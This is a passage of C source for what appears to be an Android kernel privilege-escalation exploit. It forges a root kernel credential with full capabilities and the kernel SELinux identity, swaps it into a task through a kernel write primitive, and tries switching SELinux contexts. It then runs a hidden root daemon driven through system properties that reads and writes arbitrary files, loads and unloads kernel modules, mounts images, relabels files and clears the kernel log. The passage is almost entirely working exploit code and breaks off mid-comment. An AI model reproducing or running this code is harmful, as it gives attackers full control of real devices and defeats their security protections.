    if (n > sz - 1) n = sz - 1;
    out[n] = 0;
    return n;
}

static void hex_chunk(const unsigned char *p, int n, char *out)
{
    static const char hx[] = "0123456789abcdef";
    int i;
    for (i = 0; i < n; i++) {
        out[2 * i] = hx[p[i] >> 4];
        out[2 * i + 1] = hx[p[i] & 15];
    }
    out[2 * n] = 0;
}

static int hexval(int c)
{
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

static void meta(const char *fmt, ...) __attribute__((format(printf, 1, 2)));

static void meta(const char *fmt, ...)
{
    char b[Y7S_PROP_MAX];
    va_list ap;

    va_start(ap, fmt);
    vsnprintf(b, sizeof(b), fmt, ap);
    va_end(ap);
    char nm[48];
    pname(nm, sizeof(nm), "meta");
    __system_property_set(nm, b);
}

/* 40 raw bytes per property, <= 20 chunks => <= 800 bytes per command. */
static int publish(const unsigned char *buf, int n)
{
    char name[32], hex[96];
    int i, nch = (n + 39) / 40;

    if (nch > 400) nch = 400; /* y7s-adapt: 16000 B per command (was 800) */
    for (i = 0; i < nch; i++) {
        int off = i * 40, len = n - off;
        if (len > 40) len = 40;
        char ox[40];
        pname(ox, sizeof(ox), "");
        snprintf(name, sizeof(name), "%s.o%03d", g_prop_prefix, i);
        (void)ox;
        hex_chunk(buf + off, len, hex);
        __system_property_set(name, hex);
    }
    return nch;
}


static char buf2[1200];

/* Last n bytes of the kernel log (klogctl READ_ALL never blocks). */
static int kmsg_tail(char *dst, int n)
{
    static char *kb;
    static int kl;
    int sz = klogctl(10 /* SIZE_BUFFER */, NULL, 0);
    int got;

    if (sz <= 0) return -1;
    if (!kb || kl < sz) {
        free(kb);
        kb = malloc((size_t)sz + 1);
        if (!kb) { kl = 0; return -1; }
        kl = sz;
    }
    got = klogctl(3 /* READ_ALL */, kb, kl - 1);
    if (got <= 0) return -1;
    kb[got] = 0;
    if (got > n) {
        memmove(kb, kb + got - n, (size_t)n);
        got = n;
    }
    memcpy(dst, kb, (size_t)got);
    return got;
}

/* y7s-adapt: frozen klog snapshot shared by dmesg/klogsnap/klogslice */
static char *kbuf;
static int klen;
static int ksnap_len; /* valid bytes in the FROZEN snapshot (klogsnap sets it) */

static void rootd_exec(char *cmd)
{
    static unsigned char buf[800];
    char *a[6];
    char *p = cmd;
    int na = 0, n, e, fd;
    long off, want;

    {
        /* The PC driver makes each command unique with a trailing "#<n>" so
         * the property service always sees a change; strip it before parsing
         * so it cannot land in a real argument. */
        char *h = strchr(cmd, '#');
        if (h) *h = 0;
    }
    while (*p && na < 6) {
        while (*p == ' ') p++;
        if (!*p) break;
        a[na++] = p;
        while (*p && *p != ' ') p++;
        if (*p) *p++ = 0;
    }
    if (!na) { meta("0 0 0"); return; }

    if (!strcmp(a[0], "id")) {
        n = snprintf((char *)buf, sizeof(buf), "uid=%d euid=%d gid=%d pid=%d",
                     (int)getuid(), (int)geteuid(), (int)getgid(), (int)getpid());
        meta("0 %d %d", n, publish(buf, n));
    } else if (!strcmp(a[0], "cat") && na >= 2) {
        off = na >= 3 ? strtol(a[2], NULL, 0) : 0;
        want = na >= 4 ? strtol(a[3], NULL, 0) : (long)sizeof(buf);
        if (want > (long)sizeof(buf)) want = (long)sizeof(buf);
        fd = open(a[1], O_RDONLY);
        if (fd < 0) { meta("%d 0 0", errno); return; }
        if (off > 0 && lseek(fd, off, SEEK_SET) < 0) {
            e = errno; close(fd); meta("%d 0 0", e); return;
        }
        n = (int)read(fd, buf, (size_t)want);
        e = errno;
        close(fd);
        if (n < 0) { meta("%d 0 0", e); return; }
        meta("0 %d %d", n, publish(buf, n));
    } else if (!strcmp(a[0], "ls") && na >= 2) {
        DIR *d = opendir(a[1]);
        struct dirent *de;
        int len = 0;

        if (!d) { meta("%d 0 0", errno); return; }
        while ((de = readdir(d)) != NULL) {
            int l = (int)strlen(de->d_name);
            if (len + l + 2 >= (int)sizeof(buf)) break;
            memcpy(buf + len, de->d_name, (size_t)l);
            len += l;
            buf[len++] = '\n';
        }
        closedir(d);
        meta("0 %d %d", len, publish(buf, len));
    } else if (!strcmp(a[0], "kill") && na >= 2) {
        if (kill((pid_t)strtol(a[1], NULL, 0), SIGKILL) < 0) meta("%d 0 0", errno);
        else meta("0 0 0");
    } else if (!strcmp(a[0], "chmod") && na >= 3) {
        if (chmod(a[1], (mode_t)strtol(a[2], NULL, 0)) < 0) meta("%d 0 0", errno);
        else meta("0 0 0");
    } else if (!strcmp(a[0], "insmod") && na >= 2) {
        fd = open(a[1], O_RDONLY);
        if (fd < 0) { meta("%d 0 0", errno); return; }
        errno = 0;
        n = (int)syscall(__NR_finit_module, fd, "", 0);
        e = errno;
        close(fd);
        meta("%d 0 0", n < 0 ? e : 0);
    } else if (!strcmp(a[0], "loopmount") && na >= 3) {
        /* loopmount <img> <tgt> [fstype] [mount-data]
         * On failure the reply carries the tail of the kernel log, which is
         * the only way to see why the ext4 driver said EINVAL. */
        const char *img = a[1], *tgt = a[2];
        const char *fst = na >= 4 ? a[3] : "ext2";
        const char *dat = na >= 5 ? a[4] : "seclabel";
        int own = (g_img_fd < 0);
        char dev[40];
        int step = 0, err = 0, ffd, cfd, lfd, idx;

        memset(dev, 0, sizeof(dev));
        mkdir(tgt, 0777);                          /* EEXIST is fine */
        ffd = own ? open(img, O_RDONLY) : g_img_fd;
        if (ffd < 0) { err = errno; step = 1; goto lm_done; }
        cfd = open("/dev/loop-control", O_RDWR);
        if (cfd < 0) { err = errno; step = 2; if (own) close(ffd); goto lm_done; }
        idx = (int)ioctl(cfd, 0x4C82 /* LOOP_CTL_GET_FREE */, 0);
        close(cfd);
        if (idx < 0) { err = errno; step = 3; if (own) close(ffd); goto lm_done; }
        snprintf(dev, sizeof(dev), "/dev/block/loop%d", idx);
        lfd = open(dev, O_RDWR);
        if (lfd < 0) { err = errno; step = 4; if (own) close(ffd); goto lm_done; }
        if (ioctl(lfd, 0x4C00 /* LOOP_SET_FD */, ffd) < 0) {
            err = errno; step = 5; close(lfd); if (own) close(ffd); goto lm_done;
        }
        if (mount(dev, tgt, fst, 1 /* MS_RDONLY */, dat) < 0) {
            err = errno; step = 6; close(lfd); goto lm_done;
        }
        close(lfd);
lm_done:
        if (err) {
            int kt = kmsg_tail((char *)buf, (int)sizeof(buf));
            n = snprintf((char *)buf2, sizeof(buf2),
                         "loopmount step=%d err=%d dev=%s fst=%s dat=%s | ",
                         step, err, dev[0] ? dev : "-", fst, dat);
            if (kt > 0 && kt + n < (int)sizeof(buf2)) {
                memcpy(buf2 + n, buf, (size_t)kt);
                n += kt;
            }
            meta("%d %d %d", err, n, publish((unsigned char *)buf2, n));
        } else {
            n = snprintf((char *)buf, sizeof(buf),
                         "loopmount ok dev=%s tgt=%s fst=%s dat=%s",
                         dev, tgt, fst, dat);
            meta("0 %d %d", n, publish((unsigned char *)buf, n));
        }
    } else if (!strcmp(a[0], "mount") && na >= 4) {
        unsigned long fl = na >= 5 ? strtoul(a[4], NULL, 0) : 0;
        const char *dt = na >= 6 ? a[5] : NULL;
        mkdir(a[2], 0777);
        if (mount(a[1], a[2], a[3], fl, dt) < 0) meta("%d 0 0", errno);
        else meta("0 0 0");
    } else if (!strcmp(a[0], "writehex") && na >= 4) {
        /* writehex <path> <off> <nchunks>: bytes come from
         * <prefix>.h00..h19 (hex), so the 92-byte property limit is not the
         * transfer limit - ~880 B per command. */
        char nm[48], hv[Y7S_PROP_MAX + 4];
        unsigned char out[1024];
        int total = 0, i, k;
        long off = strtol(a[2], NULL, 0);
        int nch = (int)strtol(a[3], NULL, 0);

        for (i = 0; i < nch && i < 20; i++) {
            int hn;
            snprintf(nm, sizeof(nm), "%s.h%02d", g_prop_prefix, i);
            hn = prop_get_str(nm, hv, sizeof(hv));
            for (k = 0; k + 1 < hn; k += 2) {
                int hi = hexval(hv[k]), lo = hexval(hv[k + 1]);
                if (hi < 0 || lo < 0) break;
                if (total < (int)sizeof(out))
                    out[total++] = (unsigned char)((hi << 4) | lo);
            }
        }
        fd = open(a[1], O_WRONLY | O_CREAT, 0644);
        if (fd < 0) { meta("%d 0 0", errno); return; }
        if (lseek(fd, off, SEEK_SET) < 0) {
            e = errno; close(fd); meta("%d 0 0", e); return;
        }
        n = (int)write(fd, out, (size_t)total);
        e = errno;
        close(fd);
        meta("%d %d 0", n < 0 ? e : 0, n < 0 ? 0 : n);
    } else if (!strcmp(a[0], "copy") && na >= 3) {
        /* copy <src> <dst>: kernel-space copy, so multi-MB payloads move at
         * disk speed instead of the 880 B/command property channel. */
        char tmp[4096];
        long tot = 0;
        int sfd = open(a[1], O_RDONLY), dfd;
        if (sfd < 0) { meta("%d 0 0", errno); return; }
        dfd = open(a[2], O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (dfd < 0) { e = errno; close(sfd); meta("%d 0 0", e); return; }
        for (;;) {
            ssize_t r = read(sfd, tmp, sizeof(tmp)), w, off2 = 0;
            if (r < 0) { e = errno; break; }
            if (!r) { e = 0; break; }
            while (off2 < r) {
                w = write(dfd, tmp + off2, (size_t)(r - off2));
                if (w <= 0) { e = errno; break; }
                off2 += w;
            }
            if (off2 < r) break;
            tot += r;
        }
        close(sfd);
        close(dfd);
        if (e) meta("%d 0 0", e);
        else meta("0 %d 0", (int)tot);
    } else if (!strcmp(a[0], "fscreate") && na >= 2) {
        /* fscreate <context>: every file this credential creates from now on
         * is labelled <context> (SELinux writes it as the inode's xattr on a
         * SBLABEL_MNT fs).  On /data this needs no relabelto permission. */
        int f = open("/proc/self/attr/fscreate", O_WRONLY);
        if (f < 0) { meta("%d 0 0", errno); return; }
        n = (int)write(f, a[1], strlen(a[1]));
        e = errno;
        close(f);
        if (n < 0) meta("%d 0 0", e);
        else meta("0 %d 0", n);
    } else if (!strcmp(a[0], "fscreateread")) {
        int f = open("/proc/self/attr/fscreate", O_RDONLY);
        char v[256];
        if (f < 0) { meta("%d 0 0", errno); return; }
        n = (int)read(f, v, sizeof(v) - 1);
        e = errno;
        close(f);
        if (n < 0) { meta("%d 0 0", e); return; }
        meta("0 %d %d", n, publish((unsigned char *)v, n));
    } else if (!strcmp(a[0], "getx") && na >= 2) {
        /* getx <path> [name]: the kernel answers "security.selinux" with the
         * label SELinux *adopted*, not the raw xattr, so this is the ground
         * truth for whether a mount honours fs xattrs at all. */
        const char *nm = na >= 3 ? a[2] : "security.selinux";
        char v[512];
        long r = syscall(SYS_getxattr, a[1], nm, v, sizeof(v));
        if (r < 0) { meta("%d 0 0", errno); return; }
        meta("0 %d %d", (int)r, publish((unsigned char *)v, (int)r));
    } else if (!strcmp(a[0], "setx") && na >= 3) {
        const char *nm = na >= 4 ? a[3] : "security.selinux";
        long r = syscall(SYS_setxattr, a[1], nm, a[2], (size_t)strlen(a[2]), 0);
        if (r < 0) meta("%d 0 0", errno);
        else meta("0 0 0");
    } else if (!strcmp(a[0], "listx") && na >= 2) {
        char v[512];
        long r = syscall(SYS_listxattr, a[1], v, sizeof(v));
        if (r < 0) { meta("%d 0 0", errno); return; }
        meta("0 %d %d", (int)r, publish((unsigned char *)v, (int)r));
    } else if (!strcmp(a[0], "dmsgtail") && na >= 2) {
        /* dmsgtail <n>: last n bytes of the kernel log in one command. */
        static char *kt;
        int sz = klogctl(10 /* SIZE_BUFFER */, NULL, 0), got;
        if (sz <= 0) { meta("%d 0 0", errno ? errno : EINVAL); return; }
        if (!kt) kt = malloc((size_t)sz + 1);
        if (!kt) { meta("%d 0 0", ENOMEM); return; }
        got = klogctl(3 /* READ_ALL */, kt, sz - 1);
        if (got < 0) { meta("%d 0 0", errno); return; }
        off = strtol(a[1], NULL, 0);
        if (off > got) off = got;
        if (off > 16000) off = 16000;
        if (off < 0) off = 0;
        meta("0 %d %d", (int)off,
             publish((unsigned char *)kt + got - off, (int)off));
    } else if (!strcmp(a[0], "dmesg") && na >= 2) {
        /* klogctl(READ_ALL) never blocks, unlike /dev/kmsg read(). */
        /* kbuf/klen are file-scope now (klogsnap/klogslice share them) */
        long off = strtol(a[1], NULL, 0);
        long len = na >= 3 ? strtol(a[2], NULL, 0) : (long)sizeof(buf);
        int sz = klogctl(10 /* SIZE_BUFFER */, NULL, 0);
        if (sz <= 0) { meta("%d 0 0", errno ? errno : EINVAL); return; }
        if (!kbuf || klen < sz) {
            free(kbuf);
            kbuf = malloc((size_t)sz + 1);
            if (!kbuf) { meta("%d 0 0", ENOMEM); return; }
            klen = sz;
        }
        n = klogctl(3 /* READ_ALL */, kbuf, klen - 1);
        if (n < 0) { meta("%d 0 0", errno); return; }
        kbuf[n] = 0;
        if (off > n) off = n;
        if (off + len > n) len = n - off;
        if (len > 16000) len = 16000; /* y7s-adapt: publish cap 400 chunks */
        if (len < 0) len = 0;
        meta("0 %d %d", (int)len, publish((unsigned char *)kbuf + off, (int)len));
    } else if (!strcmp(a[0], "umount") && na >= 2) {
        if (umount2(a[1], 0) < 0) meta("%d 0 0", errno);
        else meta("0 0 0");
    } else if (!strcmp(a[0], "rmmod") && na >= 2) {
        /* rmmod <name>: delete_module(2) — name WITHOUT .ko, e.g. "kernelsu".
         * Only for the GhostLock-KSU reload replay (P2 debugging). */
        long r = syscall(SYS_delete_module, a[1], 0);
        if (r < 0) meta("%d 0 0", errno);
        else meta("0 0 0");
    } else if (!strcmp(a[0], "klogsnap")) {
        /* klogsnap: freeze ONE klogctl(READ_ALL) snapshot into the static
         * kbuf. Slices are then served from the frozen copy via klogslice,
         * so the ~3-17 KB/s vendor spam cannot rotate the target lines out
         * from under the slow property channel. */
        int sz3 = klogctl(10 /* SIZE_BUFFER */, NULL, 0), got3;
        if (sz3 <= 0) { meta("%d 0 0", errno ? errno : EINVAL); return; }
        if (!kbuf || klen < sz3) {
            free(kbuf);
            kbuf = malloc((size_t)sz3 + 1);
            if (!kbuf) { klen = 0; meta("%d 0 0", ENOMEM); return; }
            klen = sz3;
        }
        ksnap_len = klogctl(3 /* READ_ALL */, kbuf, klen - 1);
        e = errno;
        if (ksnap_len < 0) { ksnap_len = 0; meta("%d 0 0", e); return; }
        kbuf[ksnap_len] = 0;
        meta("0 %d 0", ksnap_len);
        (void)got3; (void)sz3;
    } else if (!strcmp(a[0], "klogslice") && na >= 2) {
        /* klogslice <off> <len>: slice the FROZEN klogsnap snapshot. */
        off = strtol(a[1], NULL, 0);
        want = na >= 3 ? strtol(a[2], NULL, 0) : 16000;
        if (want > 16000) want = 16000;
        if (ksnap_len <= 0) { meta("0 0 0"); return; }
        if (off > ksnap_len) off = ksnap_len;
        if (off + want > ksnap_len) want = ksnap_len - off;
        if (want < 0) want = 0;
        meta("0 %d %d", (int)want,
             want > 0 ? publish((unsigned char *)kbuf + off, (int)want) : 0);
    } else if (!strcmp(a[0], "klogclear")) {
        /* klogclear: syslog ACTION_CLEAR — after this the ring refills from
         * offset 0, so slice reads at low offsets are drift-free (the vendor
         * spam rotates a full ring in ~170 s, which kills naive tail reads). */
        if (klogctl(5 /* CLEAR */, NULL, 0) < 0) meta("%d 0 0", errno);
        else meta("0 0 0");
    } else if (!strcmp(a[0], "klogdump") && na >= 2) {
        /* klogdump <path>: whole kernel ring -> file in one command.  The
         * property channel moves 800 B per command while the vendor log spam
         * rotates the 512 KB ring at ~3 KB/s, so slice reads lose the race;
         * one on-device dump + adb pull wins it. */
        int sz2 = klogctl(10 /* SIZE_BUFFER */, NULL, 0), got2, dfd2, off3 = 0;
        char *kb2;
        if (sz2 <= 0) { meta("%d 0 0", errno ? errno : EINVAL); return; }
        kb2 = malloc((size_t)sz2 + 1);
        if (!kb2) { meta("%d 0 0", ENOMEM); return; }
        got2 = klogctl(3 /* READ_ALL */, kb2, sz2 - 1);
        if (got2 < 0) { e = errno; free(kb2); meta("%d 0 0", e); return; }
        dfd2 = open(a[1], O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (dfd2 < 0) { e = errno; free(kb2); meta("%d 0 0", e); return; }
        while (off3 < got2) {
            ssize_t w2 = write(dfd2, kb2 + off3, (size_t)(got2 - off3));
            if (w2 <= 0) { e = errno; break; }
            off3 += (int)w2;
        }
        close(dfd2);
        free(kb2);
        if (off3 < got2) meta("%d 0 0", EIO);
        else meta("0 %d 0", got2);
    } else {
        meta("%d 0 0", EINVAL);
    }
}

static void rootd_loop(void)
{
    char cmd[Y7S_PROP_MAX], last[Y7S_PROP_MAX], nm[48];
    int n;

    prctl(PR_SET_NAME, "i7rootd", 0, 0, 0);
    last[0] = 0;
    meta("0 0 0");
    pname(nm, sizeof(nm), "daemon");
    __system_property_set(nm, "i7rootd");
    pname(nm, sizeof(nm), "boot");
    __system_property_set(nm, "root");
    for (;;) {
        pname(nm, sizeof(nm), "cmd");
        n = prop_get_str(nm, cmd, sizeof(cmd));
        if (n > 0 && strcmp(cmd, "-") != 0 && strcmp(cmd, last) != 0) {
            strncpy(last, cmd, sizeof(last) - 1);
            last[sizeof(last) - 1] = 0;
            meta("9 0 0");                      /* busy */
            rootd_exec(cmd);
            pname(nm, sizeof(nm), "cmd");
            __system_property_set(nm, "-");
        }
        usleep(300000);
    }
}

/* The thread that gets its own cred *field* swapped (a cred pointer swap only
 * changes the task_struct it is written to, and threads do not share the
 * field).  It has to exist before the leak so that it is the newest entry in
 * init_task.tasks - the leak payload - and it polls getuid() rather than
 * spinning without syscalls. */
static void *act_thread(void *arg)
{
    int i;

    (void)arg;
    prctl(PR_SET_NAME, "y7sact", 0, 0, 0);
    for (i = 0; i < 6000; i++) {
        if (getuid() == 0) break;
        usleep(200000);
    }
    if (getuid() != 0) {
        prctl(PR_SET_NAME, "y7snoact", 0, 0, 0);
        for (;;) pause();
    }
    rootd_loop();                       /* never returns */
    return NULL;
}

/* Runs in the task whose cred pointer was swapped.  No path syscall is
 * required for the actual goal (init_module takes a user buffer); comm is the
 * evidence channel, because the u:r:init:s0 domain cannot create files in
 * /data/local/tmp (policy only grants getattr on shell_data_file). */
static void post_root_work(void)
{
    char name[16];
    int rc = -1, e = 0;

    /* cred+0x10 (sgid:euid) is a side-write casualty, so the trigger is
     * getuid() == 0 (uid sits at +0x04 and is untouched), and the module load
     * has to happen right here: the pre-copied image plus the inherited
     * CAP_SYS_MODULE and the u:r:init:s0 sys_module allow are all that
     * init_module() needs.  No path lookup, no file access. */
    if (g_rootd_mode)
        rootd_loop();
    if (g_modbuf) {
        errno = 0;
        rc = (int)syscall(__NR_init_module, g_modbuf, g_modlen, "");
        e = errno;
        worker_report(rc == 0 ? "INITMOD_OK" : "INITMOD_FAIL", g_modpath, e);
        snprintf(name, sizeof(name), "i7%03d%03d", rc == 0 ? 0 : 1,
                 e > 999 ? 999 : (e < 0 ? 0 : e));
        prctl(PR_SET_NAME, name, 0, 0, 0);
        lg("[i7] init_module rc=%d errno=%d comm=%s\n", rc, e, name);
        lg_sync();
    }
    for (;;) {
        worker_cmd_once();
        usleep(500000);
    }
}

/* The SELinux process attributes are mode 0666 and shell-owned, so the *open*
 * succeeds in the shell domain even though the *write* is denied there.  Keep
 * the fds across the cred swap and the writes are then judged against the new
 * (kernel) domain: PROCESS__SETCURRENT / SETEXEC / SETFSCREATE. */
static int g_fd_attr[3] = { -1, -1, -1 };     /* current, exec, fscreate */

static void attr_fds_open(void)
{
    static const char *p[3] = { "/proc/self/attr/current",
                                "/proc/self/attr/exec",
                                "/proc/self/attr/fscreate" };
    int i;

    for (i = 0; i < 3; i++) {
        g_fd_attr[i] = open(p[i], O_WRONLY);
        lg("[attr] open %s -> fd=%d errno=%d\n", p[i], g_fd_attr[i], errno);
    }
}

/* Tries a list of target contexts on one attribute fd; returns the number that
 * were accepted and records the first error class seen. */
static int attr_try(int which, const char **ctxs, int nctx, int *first_err)
{
    int i, ok = 0;

    *first_err = 0;
    if (g_fd_attr[which] < 0) { *first_err = -1; return 0; }
    for (i = 0; i < nctx; i++) {
        size_t len = strlen(ctxs[i]);
        long r;
        errno = 0;
        r = write(g_fd_attr[which], ctxs[i], len);
        if (r == (long)len) ok++;
        else if (!*first_err) *first_err = errno;
    }
    return ok;
}

/* Capability / access matrix, executable from any context that may syscall.
 * Returns a bit mask, and also fills `out` with the human readable version. */
#define PR_CAP_OK       0x01   /* finit_module(-1) -> EBADF: may_init_module ok */
#define PR_MKDIR_OK     0x02
#define PR_CREAT_OK     0x04
#define PR_READ_OK      0x08
#define PR_INITMOD_OK   0x10   /* init_module reached the loader (EINVAL etc.) */
#define PR_PROC_OK      0x20   /* /proc/self/status readable */
#define PR_WROTE_LOG    0x40   /* the inherited log fd accepted a write */

static int probe_matrix(char *out, int outsz)
{
    int flags = 0, fd, e2, m, r;
    long rc2;
    char line[256];
    int ln = 0;

    if (out && outsz > 0) out[0] = 0;

#define POUT(...) do { if (ln < (int)sizeof(line)) \
        ln += snprintf(line + ln, sizeof(line) - (size_t)ln, __VA_ARGS__); } while (0)

    /* Domain first: if setcon is accepted here, everything below runs in the
     * new domain, which is exactly what we want to find out. */
    {
        static const char *cur_ctx[] = { "u:r:init:s0", "u:r:vendor_init:s0",
                                         "u:r:su:s0", "u:r:kernel:s0" };
        static const char *exec_ctx[] = { "u:r:init:s0", "u:r:su:s0" };
        static const char *fs_ctx[] = { "u:object_r:shell_data_file:s0" };
        int e1 = 0, e2b = 0, e3 = 0;
        int n1 = attr_try(0, cur_ctx, 4, &e1);
        int n2 = attr_try(1, exec_ctx, 2, &e2b);
        int n3 = attr_try(2, fs_ctx, 1, &e3);

        if (n1) flags |= 0x01;
        if (n2) flags |= 0x02;
        if (n3) flags |= 0x04;
        POUT("setcon=%d/%d setexec=%d/%d setfscreate=%d/%d ",
             n1, e1, n2, e2b, n3, e3);
    }

    m = open("/proc/self/status", O_RDONLY);
    if (m >= 0) { flags |= PR_PROC_OK; close(m); }
    POUT("proc=%d ", (flags & PR_PROC_OK) ? 1 : 0);

    errno = 0;
    rc2 = syscall(__NR_finit_module, -1, "", 0);
    e2 = errno;
    if (rc2 == -1 && e2 == EBADF) flags |= PR_CAP_OK;
    POUT("finit_module=%ld/%d ", rc2, e2);

    errno = 0;
    r = mkdir("/data/local/tmp/y7s_r_dir", 0755);
    e2 = errno;
    if (r == 0) flags |= PR_MKDIR_OK;
    POUT("mkdir=%d/%d ", r, e2);

    errno = 0;
    fd = open("/data/local/tmp/y7s_r_file", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    e2 = errno;
    if (fd >= 0) {
        flags |= PR_CREAT_OK;
        (void)!write(fd, "root\n", 5);
        close(fd);
    }
    POUT("creat=%d/%d ", fd, e2);

    errno = 0;
    fd = open("/data/local/tmp/y7s.go", O_RDONLY);
    e2 = errno;
    if (fd >= 0) { flags |= PR_READ_OK; close(fd); }
    POUT("read=%d/%d ", fd, e2);

    errno = 0;
    r = (int)syscall(__NR_init_module, (void *)0, 0UL, "");
    e2 = errno;
    if (r == -1 && e2 != EPERM) flags |= PR_INITMOD_OK;
    POUT("init_module=%d/%d dir2=%d", r, e2, (int)mkdir("/data/local/tmp/y7s_r_dir2", 0755));

    if (g_log) {
        int lfd = fileno(g_log);
        if (lfd >= 0) {
            char hdr[64];
            int hn = snprintf(hdr, sizeof(hdr), "[probe pid=%d] ", (int)getpid());
            if (write(lfd, hdr, (size_t)hn) == hn &&
                write(lfd, line, (size_t)ln) == ln &&
                write(lfd, "\n", 1) == 1)
                flags |= PR_WROTE_LOG;
        }
    }
    if (out && outsz > 0)
        snprintf(out, (size_t)outsz, "%s%s", line, (flags & PR_WROTE_LOG) ? " log=1" : " log=0");
#undef POUT
    return flags;
}

/* encodable in comm: "y7r<hex>" — readable from /proc/<pid>/comm even for a
 * zombie, so no filesystem access is needed to get the verdict out. */
static void probe_encode_comm(int flags)
{
    char nm[16];
    snprintf(nm, sizeof(nm), "y7r%02x", flags & 0xFF);
    syscall(__NR_prctl, 15, (unsigned long)nm, 0, 0, 0);
}

/* Runs in the forked child only.  copy_creds() has already laundered the
 * shared cred into cred_jar (prepare_creds() memcpy plus
 * security_prepare_creds()), so this task owns an ordinary heap cred with
 * uid 0, full caps and sid 1 — and no kernel stack of its own points at any
 * window.  Everything here is therefore a plain syscall.
 *
 * The report has to travel without creating files: the sid=1 (kernel) SELinux
 * type is not expected to hold file permissions, so we write into the log fd
 * the parent opened *before* the swap, and we leave directory side effects the
 * host can see from adb. */
static void carrier_child(void)
{
    char b[3000];
    char hdr[64];
    int n = 0, fd, m, r, lfd, hn;
    long rc2;
    int e2;

    lfd = g_log ? fileno(g_log) : -1;

#define NOTE(...) do { if (n < (int)sizeof(b)) \
        n += snprintf(b + n, sizeof(b) - (size_t)n, __VA_ARGS__); } while (0)
    NOTE("uid=%d euid=%d gid=%d egid=%d pid=%d\n",
         (int)getuid(), (int)geteuid(), (int)getgid(), (int)getegid(),
         (int)getpid());
    m = open("/proc/self/status", O_RDONLY);
    if (m >= 0) {
        r = (int)read(m, b + n, sizeof(b) - (size_t)n - 1);
        close(m);
        if (r > 0) n += r;
    } else {
        NOTE("open(/proc/self/status) errno=%d\n", errno);
    }

    /* capability-class probe: may_init_module() runs before the fd lookup, so
     * EBADF means CAP_SYS_MODULE survived both DAC and SELinux. */
    errno = 0;
    rc2 = syscall(__NR_finit_module, -1, "", 0);
    e2 = errno;
    NOTE("finit_module(-1) rc=%ld errno=%d %s\n", rc2, e2,
         (rc2 == -1 && e2 == EBADF) ? "==> capability class OK" :
         (rc2 == -1 && e2 == EPERM) ? "==> denied (capability class)" :
         "==> other");

    /* file-class probes: side effects the host can see from adb */
    errno = 0;
    r = mkdir("/data/local/tmp/y7s_r_dir", 0755);
    NOTE("mkdir(tmp) rc=%d errno=%d\n", r, errno);
    errno = 0;
    fd = open("/data/local/tmp/y7s_r_file", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    e2 = errno;
    NOTE("open(tmp,O_CREAT) fd=%d errno=%d\n", fd, e2);
    if (fd >= 0) { (void)!write(fd, "root\n", 5); close(fd); }
    errno = 0;
    fd = open("/data/local/tmp/y7s.go", O_RDONLY);
    e2 = errno;
    NOTE("open(go file) fd=%d errno=%d %s\n", fd, e2,
         fd >= 0 ? "==> filesystem reachable" : "==> filesystem closed");
    if (fd >= 0) close(fd);
    errno = 0;
    r = (int)syscall(__NR_init_module, (void *)0, 0UL, "");
    NOTE("init_module(NULL,0) rc=%d errno=%d\n", r, errno);
    errno = 0;
    r = (int)syscall(__NR_delete_module, "nosuchmod", 0UL);
    NOTE("delete_module(nosuch) rc=%d errno=%d\n", r, errno);

    /* report through the fd opened before the swap */
    if (lfd >= 0) {
        hn = snprintf(hdr, sizeof(hdr), "[child pid=%d]\n", (int)getpid());
        (void)!write(lfd, hdr, (size_t)hn);
        (void)!write(lfd, b, (size_t)n);
        (void)!write(lfd, "\n", 1);
    }
    /* last resort: side effects and an exit code nobody needs to reap-free:
     * main never wait()s, so /proc/<pid>/stat field 52 keeps this code. */
    {
        int code = 0;
        if (open("/data/local/tmp/y7s.go", O_RDONLY) >= 0) code |= 1;
        if (open("/data/local/tmp/y7s_r_dir2", O_RDONLY | O_DIRECTORY) >= 0) code |= 2;
        _exit(code);
    }
#undef NOTE
}

static unsigned char g_cred_image[G3_W_SIZE];   /* the fake cred img */

static void *cred_stamp_thread(void *arg)
{
    uint64_t copy_sp = 0, W, v;
    uint32_t u32;

    (void)arg;
    memset(g_cred_image, 0, sizeof(g_cred_image));
    u32 = 0x40000000u;                       /* usage: big enough to never free */
    memcpy(g_cred_image + 0x00, &u32, 4);
    /* uid..fsgid (0x04..0x24) stay 0: uid = gid = euid = fsuid = 0 */
    v = G3_CAP_FULL;
    memcpy(g_cred_image + 0x30, &v, 8);      /* cap_permitted */
    memcpy(g_cred_image + 0x38, &v, 8);      /* cap_effective */
    memcpy(g_cred_image + 0x40, &v, 8);      /* cap_bset      */
    v = Y7S_ROOT_USER + g_slide;
    memcpy(g_cred_image + 0x80, &v, 8);
    v = Y7S_INIT_USER_NS + g_slide;
    memcpy(g_cred_image + 0x88, &v, 8);
    v = Y7S_INIT_GROUPS + g_slide;
    memcpy(g_cred_image + 0x90, &v, 8);
    u32 = 0;                                 /* osid == 0 */
    memcpy(g_cred_image + G3_CRED_SEC_OFF, &u32, 4);
    u32 = G3_CRED_SEC_SID;                   /* sid = SECINITSID_KERNEL */
    memcpy(g_cred_image + G3_CRED_SEC_OFF + 4, &u32, 4);
    /* cred->security is patched to W + G3_CRED_SEC_OFF by setsp_probe, which
     * is the only place that knows W before the stamp. */
    g_final_patch_off = 0x78;
    g_final_patch_base = (int)G3_CRED_SEC_OFF;
    g_final_image = g_cred_image;

    if (setsp_probe(&copy_sp) < 0) {
        atomic_store(&g_cred_rc, -1);
        return NULL;
    }
    W = copy_sp + 0x30;
    g_fake_cred = W;
    atomic_store(&g_cred_rc, atomic_load(&g_final_rc));
    atomic_store(&g_cred_ready, 1);
    /* never enter the kernel again: the image is live memory now */
    for (;;) __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static void *victim_thread(void *arg)
{
    uint64_t copy_sp = 0;    unsigned char buf[G3_W_SIZE];
    const char *why = "";
    int fd = -1, rc, serr;
    struct sched_param sp;

    (void)arg;
    atomic_store(&g_victim_tid, (int)syscall(SYS_gettid));

    /* pin SCHED_BATCH (prio 120) so the trigger's SCHED_NORMAL is a real change */
    memset(&sp, 0, sizeof(sp));
    if (syscall(SYS_sched_setscheduler, 0, SCHED_BATCH, &sp) != 0)
        lg("[victim] sched_setscheduler(BATCH) errno=%d (continuing)\n", errno);

    /* ---- [2] WINDOW, MEASURED BEFORE ANYTHING IS STAGED ------------------
     * setsp_probe() reads the SP of do_ipv6_setsockopt's frame off perf while
     * this very thread hammers the stamping call.  It has to happen first:
     * the probe's own copies rewrite the window area, and doing that after the
